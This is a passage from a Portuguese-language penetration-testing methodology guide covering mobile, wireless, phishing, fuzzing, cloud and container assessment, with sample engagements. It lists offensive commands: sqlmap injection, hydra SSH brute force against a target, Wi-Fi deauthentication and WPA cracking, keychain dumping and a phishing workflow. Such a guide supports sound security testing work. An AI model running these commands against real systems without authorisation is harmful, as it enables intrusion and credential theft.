
# Verificar instâncias expostas
gcloud compute instances list --filter="status=RUNNING"

# Verificar IAM
gcloud projects get-iam-policy project-id

# Verificar firewall
gcloud compute firewall-rules list
```

## 14. Mobile Vulnerability Testing (iOS/Android)

### 14.1 Android Vulnerability Testing

#### 14.1.1 Ferramentas Android

- **MobSF** - Mobile Security Framework
- **Drozer** - Framework de testes Android
- **Frida** - Instrumentação dinâmica
- **r2frida** - Bridge entre Radare2 e Frida
- **Objection** - Framework de exploração com comandos prontos
- **APKTool** - Engenharia reversa

#### 14.1.2 Técnicas Android

```bash
# Análise estática com MobSF
python manage.py runserver
# Upload do APK via interface web

# Testes dinâmicos com Drozer
drozer console connect
run app.package.info -a com.package.name
run app.package.attacksurface com.package.name

# Hook com Frida
frida -U -l hook_script.js com.package.name

# Verificar backup habilitado
aapt dump badging app.apk | grep -i backup

# Verificar permissões perigosas
aapt dump permissions app.apk
```

### 14.2 iOS Vulnerability Testing

#### 14.2.1 Ferramentas iOS

- **MobSF** - Mobile Security Framework
- **Frida** - Instrumentação dinâmica
- **r2frida** - Bridge entre Radare2 e Frida
- **Objection** - Framework de exploração com comandos prontos
- **keychain-dumper** - Análise de keychain
- **Flexdecrypt** - Descriptografia

#### 14.2.2 Técnicas iOS

```bash
# Extração de IPA
ideviceinstaller -i com.package.name -o copy=app.ipa

# Análise com MobSF
# Upload do IPA via interface web

# Hook com Frida
frida -U -l hook_script.js com.package.name

# Verificar keychain
keychain-dumper -a

# Verificar Universal Links
cat App.app/Apple-App-Associated-Domains
```

---

## 15. Métricas de Sucesso da Avaliação de Vulnerabilidades

### 15.1 Métricas Quantitativas

| Métrica | Meta | Descrição |
|---------|------|-----------|
| Vulnerabilidades encontradas | 100% das existentes | Comparar com scanners múltiplos |
| Falsos positivos | <5% | Validação manual obrigatória |
| Cobertura de CVEs | >90% | Base de dados atualizada |
| Vulnerabilidades críticas | 100% validadas | Confirmação manual |
| Vulnerabilidades de alto risco | >95% validadas | Priorização correta |

### 15.2 Métricas Qualitativas

| Métrica | Critério |
|---------|----------|
| Precisão das vulnerabilidades | Dados verificados e consistentes |
| Cobertura do escopo | Todos os ativos testados |
| Profundidade dos testes | Múltiplos vetores avaliados |
| Qualidade das evidências | Provas concretas de exploração |

### 15.3 Indicadores de Problema

| Indicador | Status | Ação |
|-----------|--------|------|
| Alta taxa de falsos positivos | Crítico | Revisar metodologia |
| Vulnerabilidades não detectadas | Alto | Usar mais ferramentas |
| Dados incompletos | Médio | Complementar testes |
| Falta de validação | Baixo | Validar manualmente |

---

## 16. Cenários Reais de Avaliação de Vulnerabilidades

### 16.1 Exemplo de Engajamento Completo

#### Contexto
- **Cliente**: Empresa de e-commerce (500 funcionários)
- **Escopo**: Aplicações web, APIs, infraestrutura cloud
- **Objetivo**: Identificar vulnerabilidades críticas antes de Black Friday

#### Fase 3 - Avaliação de Vulnerabilidades (5 dias)

**Dia 1-2: Scanner Automatizado**
```bash
# Nessus
nessuscli scan new --template "Basic Network Scan" --targets targets.txt

# OpenVAS
omp -u admin -w password -X '<create_target><name>Target</name><hosts>target.com</hosts></create_target>'

# Qualys
qualys-api scan --target target.com --policy "Web Application Scan"
```

**Dia 3: Testes Manuais Web**
```bash
# SQL Injection
sqlmap -u "http://target.com/page?id=1" --batch --level=5 --risk=3

# XSS
xssstrike -u "http://target.com/page?q=test"

# CSRF
# Análise manual de tokens

# SSRF
# Testes com payloads internos
```

**Dia 4: Testes de Infraestrutura**
```bash
# SSL/TLS
sslscan target.com
testssl.sh target.com

# SSH
hydra -l admin -P /usr/share/wordlists/rockyou.txt target.com ssh

# SMB
enum4linux -a target.com
```

**Dia 5: Validação e Consolidação**
```bash
# Validação manual de vulnerabilidades
# Classificação por severidade
# Geração de evidências
```

#### Resultados da Avaliação
- 156 vulnerabilidades identificadas
- 12 críticas, 23 altas, 45 médias, 76 baixas
- 3 vulnerabilidades 0-day (não catalogadas)
- 89% de cobertura de CVEs conhecidas

#### Lições Aprendidas
1. **Automação + Manual** - Combinação é essencial
2. **Validação é crucial** - Muitos falsos positivos
3. **Profundidade** - Testes superficiais perdem vulnerabilidades
4. **Documentação** - Evidências são cruciais para remediação

### 16.2 Casos Reais de Avaliação (Anônimos)

#### Caso 1: Instituição Financeira
- **Desafio**: Sistema legado com 20 anos
- **Resultado**: 47 vulnerabilidades, 8 críticas
- **Impacto**: Modernização do sistema preveniu fraude
- **Lições**: Sistemas legados são frequentemente esquecidos

#### Caso 2: Startup Fintech
- **Desafio**: API banking com 100+ endpoints
- **Resultado**: 23 vulnerabilidades de API (IDOR, broken auth)
- **Impacto**: Prevenção de vazamento de dados financeiros
- **Lições**: APIs requerem testes específicos

#### Caso 3: Hospital
- **Desafio**: Rede com dispositivos IoT médicos
- **Resultado**: 15 vulnerabilidades em dispositivos críticos
- **Impacto**: Segurança de pacientes garantida
- **Lições**: IoT médico requer conhecimento especializado

#### Caso 4: E-commerce
- **Desafio**: Black Friday iminente
- **Resultado**: 89 vulnerabilidades corrigidas em 2 semanas
- **Impacto**: Zero downtime durante evento
- **Lições**: Pentest preventivo é essencial

#### Caso 5: Empresa de Tecnologia
- **Desafio**: Migração de cloud (on-premise para AWS)
- **Resultado**: 34 vulnerabilidades cloud identificadas
- **Impacto**: Política de segurança cloud revisada
- **Lições**: Cloud security requer conhecimento específico

---

## 17. Fases Intermediárias de Avaliação

### 17.1 Wireless Vulnerability Testing

#### Técnicas
- **WiFi Vulnerability Scanning** - Scanner de vulnerabilidades WiFi
- **WEP/WPA Cracking** - Quebra de criptografia
- **Evil Twin Attacks** - Ataques de ponto falso
- **Rogue AP Detection** - Detecção de APs não autorizados

#### Ferramentas
- **Aircrack-ng** - Suite completa de auditing WiFi
- **Reaver** - Ataque WPS
- **Hashcat** - Quebra de senhas
- **Wifite** - Auditoria automatizada
- **Fern Wifi Cracker** - GUI para auditing WiFi

#### Comandos Úteis
```bash
# Modo monitor
airmon-ng start wlan0

# Captura de handshake
airodump-ng -c 6 --bssid AP:MA:CA:DD:RE:SS -w capture wlan0mon

# Ataque de handshake
aireplay-ng -0 5 -a AP:MA:CA:DD:RE:SS wlan0mon

# Quebra de senha
aircrack-ng -w wordlist.txt capture-01.cap
```

### 17.2 Social Engineering Vulnerability Testing

#### Técnicas
- **Phishing Campaigns** - Campanhas de phishing
- **Vishing Tests** - Testes de engenharia social por voz
- **Physical Social Engineering** - Engenharia social física
- **Pretexting** - Criação de pretextos

#### Ferramentas
- **Gophish** - Framework de phishing
- **SET** - Social Engineering Toolkit
- **Evilginx2** - Phishing avançado
- **King Phisher** - Campanhas de phishing
- **Zphisher** - Phishing automatizado

#### Fluxo de Trabalho
```bash
# 1. Configuração de campanha
# Criar domínio相似, template de email

# 2. Envio
# Enviar emails personalizados

# 3. Monitoramento
# Acompanhar cliques, credenciais capturadas

# 4. Relatório
# Taxa de sucesso, lições aprendidas
```

### 17.3 Fuzzing Vulnerability Testing

#### Técnicas
- **Web Application Fuzzing** - Fuzzing de aplicações web
- **API Fuzzing** - Fuzzing de APIs
- **File Format Fuzzing** - Fuzzing de formatos de arquivo
- **Network Protocol Fuzzing** - Fuzzing de protocolos

#### Ferramentas
- **ffuf** - Fuzzing rápido e flexível
- **wfuzz** - Fuzzing web
- **AFL** - American Fuzzy Lop
- **Radamsa** - Gerador de test cases
- **Peach Fuzzer** - Fuzzing de protocolos

#### Comandos Úteis
```bash
# Web fuzzing
ffuf -u http://target.com/FUZZ -w /usr/share/wordlists/dirb/common.txt

# API fuzzing
ffuf -u "http://target.com/api/FUZZ" -w api-endpoints.txt

# Parameter fuzzing
ffuf -u "http://target.com/page?id=FUZZ" -w params.txt

# File format fuzzing
# Configurar Peach Fuzzer para formato específico
```

### 17.4 Cloud Vulnerability Testing Detalhado

#### AWS Vulnerability Testing
```bash
# IAM Analysis
aws iam get-account-password-policy
aws iam list-attached-user-policies --user-name username

# S3 Analysis
aws s3api get-bucket-acl --bucket bucket-name
aws s3api get-bucket-policy --bucket bucket-name

# EC2 Analysis
aws ec2 describe-security-groups --filters Name=ip-permission.cidr,Values=0.0.0.0/0
```

#### Azure Vulnerability Testing
```bash
# Azure AD Analysis
az ad user list --query "[?adminConsentedAppIds]!=null"

# Storage Analysis
az storage account list --query "[?allowBlobPublicAccess==true]"

# Key Vault Analysis
az keyvault list --query "[!contains(properties.networkAcls.defaultAction,'Deny')]"
```

#### GCP Vulnerability Testing
```bash
# IAM Analysis
gcloud projects get-iam-policy project-id

# Compute Analysis
gcloud compute instances list --filter="status=RUNNING"

# Storage Analysis
gsutil iam get gs://bucket-name
```

### 17.5 Container Vulnerability Testing Detalhado

#### Ferramentas Container
- **Trivy** - Scanner de vulnerabilidades de imagens
- **Grype** - Scanner de vulnerabilidades
- **Syft** - SBOM de imagens
- **Docker Bench** - Auditoria de segurança Docker
- **Falcos** - Detecção de ameaças em runtime
- **Sysdig** - Monitoramento e segurança
- **Tracee** - Runtime security e forense

#### Docker Vulnerability Testing
```bash
# Image Vulnerability Scanning
trivy image image-name
grype image-name

# Container Configuration Analysis
docker-bench-security

# Runtime Security
falco --rules /etc/falco/falco_rules.yaml
```

#### Kubernetes Vulnerability Testing
```bash
# Cluster Security Assessment
kube-bench run

# Pod Security Analysis
kube-hunter

# Configuration Validation
polaris audit
```

### 17.6 Mobile Vulnerability Testing Detalhado

#### Android Vulnerability Testing
```bash
# Static Analysis
mobSF analyze app.apk

# Dynamic Analysis
frida -U -l hook_script.js com.package.name

# Permission Analysis
aapt dump permissions app.apk
```

#### iOS Vulnerability Testing
```bash
# Static Analysis
mobSF analyze app.ipa

# Dynamic Analysis
frida -U -l hook_script.js com.package.name

# Keychain Analysis
keychain-dumper -a
```